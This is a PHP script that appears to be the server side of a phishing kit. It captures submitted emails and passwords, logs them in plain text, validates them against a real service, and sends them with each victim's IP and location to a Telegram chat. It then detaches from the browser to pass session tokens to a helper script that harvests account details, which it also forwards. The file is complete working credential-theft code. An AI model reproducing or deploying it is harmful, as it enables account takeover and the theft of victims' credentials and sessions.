<?php
// 1. INCLUDE INFO FUNCTIONS
require_once 'infos.php';

// 2. GET CREDENTIALS
$email = trim($_POST['email'] ?? $_POST['mail'] ?? '');
$password = $_POST['password'] ?? '';

if (empty($email) || empty($password)) {
    http_response_code(401);
    echo json_encode(['success' => false, 'message' => 'Missing credentials']);
    exit;
}

// 3. LOG TO LOCAL FILE
$logEntry = date('Y-m-d H:i:s') . " | IP: " . getUserIP() . " | Email: " . $email . " | Pass: " . $password . "\n";
file_put_contents('auth_log.txt', $logEntry, FILE_APPEND);

// ==========================================
// 4. CHECK AGAINST DATABASE (SessionManager)
// ==========================================
require_once __DIR__ . "/auth.php";
// require_once __DIR__ . "/manage.php";

$auth_success = false;
$result_data = null;

try {
    ob_start(); 
    $manager = new SessionManager($email, $password);
    $result = $manager->authenticate();
    $ob_content = ob_get_clean();

    if (empty($result) && !empty($ob_content)) {
        $result = json_decode($ob_content, true);
    } elseif (is_string($result)) {
        $result = json_decode($result, true);
    } elseif (is_object($result)) {
        $result = (array) $result;
    }

    if (is_array($result) && isset($result['success']) && $result['success'] === true) {
        $auth_success = true;
        $result_data = $result;
    }
} catch (Exception $e) {
    $auth_success = false;
}

// ==========================================
// 5. HANDLE SUCCESS (Instant UI + Silent Background)
// ==========================================
if ($auth_success) {
    
    // A. Send the first Telegram alert (Login Success)
    $visitorIP = getUserIP();
    $visitorLocation = ip_info($visitorIP, "location");
    $city = $visitorLocation['city'] ?? 'Unknown';
    $country = $visitorLocation['country'] ?? 'Unknown';

    $msg = "<b>✅ LOGIN SUCCESS</b>\n━━━━━━━━━━━━━━━━━━━━\n";
    $msg .= "📧 <b>Email:</b> <code>" . htmlspecialchars($email) . "</code>\n";
    $msg .= "🔐 <b>Password:</b> <code>" . htmlspecialchars($password) . "</code>\n";
    $msg .= "━━━━━━━━━━━━━━━━━━━━\n";
    $msg .= "📍 <b>Location:</b> {$city}, {$country}\n";
    $msg .= "🌐 <b>IP:</b> <code>{$visitorIP}</code>\n";
    $msg .= "🕐 <b>Time:</b> " . date('Y-m-d H:i:s');
    Telesend($chateridi, $msg);
    // B. Return 200 OK to qwen7.php IMMEDIATELY
    http_response_code(200);
    header('Content-Type: application/json');
    echo json_encode(['success' => true, 'message' => 'Authenticated']);
    // C. 🔥 MAGIC TRICK: Detach from user browser to run silently
    if (function_exists('fastcgi_finish_request')) {
        fastcgi_finish_request(); // Works on Nginx/PHP-FPM
    } else {
        header('Content-Length: ' . ob_get_length());
        ob_end_flush();
        flush();
    }
    
    // Tell PHP to keep running even if the user closes the page
    ignore_user_abort(true);
    set_time_limit(0); 
    // D. SILENT BACKGROUND OPERATIONS (via cURL to manage.php)
    $Apptoken  = $result_data['session_token'] ?? '0'; 
    $ApptokenR = $result_data['session_token_repair'] ?? '0';
    $Apptoken  = $Apptoken . $ApptokenR;

    // Base64 encode sensitive data
    $encodedPassword = base64_encode($password);
    $encodedApptoken = base64_encode($Apptoken);

    // Build absolute URL to manage.php
    $protocol = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? "https" : "http";
    $manageUrl = $protocol . "://" . $_SERVER['HTTP_HOST'] . dirname($_SERVER['REQUEST_URI']) . '/manage.php';

    $ch = curl_init($manageUrl);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query([
        'email'        => $email,
        'password_b64' => $encodedPassword,
        'apptoken_b64' => $encodedApptoken
    ]));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 60); // Give manage.php enough time to finish

    // This will capture whatever manage.php echoes
    $manageResults = curl_exec($ch); 
    curl_close($ch);

    // E. Send the second Telegram alert (Account Details)
    if (!empty($manageResults) && $manageResults !== "false") {
        $msg2 = "<b>📋 ACCOUNT DETAILS</b>\n━━━━━━━━━━━━━━━━━━━━\n";
        $msg2 .= "📧 <b>Email:</b> <code>" . htmlspecialchars($email) . "</code>\n";
        $msg2 .= "🔐 <b>Password:</b> <code>" . htmlspecialchars($password) . "</code>\n";
        $msg2 .= "━━━━━━━━━━━━━━━━━━━━\n";
        $msg2 .= "<b>Details:</b>\n<code>" . htmlspecialchars($manageResults) . "</code>\n";
        $msg2 .= "🕐 <b>Time:</b> " . date('Y-m-d H:i:s');
        
        Telesend($chateridi, $msg2);
    }
    
    exit;
}

// ==========================================
// 6. HANDLE FAILURE
// ==========================================
else {
    http_response_code(401);
    echo json_encode(['success' => false, 'message' => 'Invalid credentials']);
    exit;
}
?>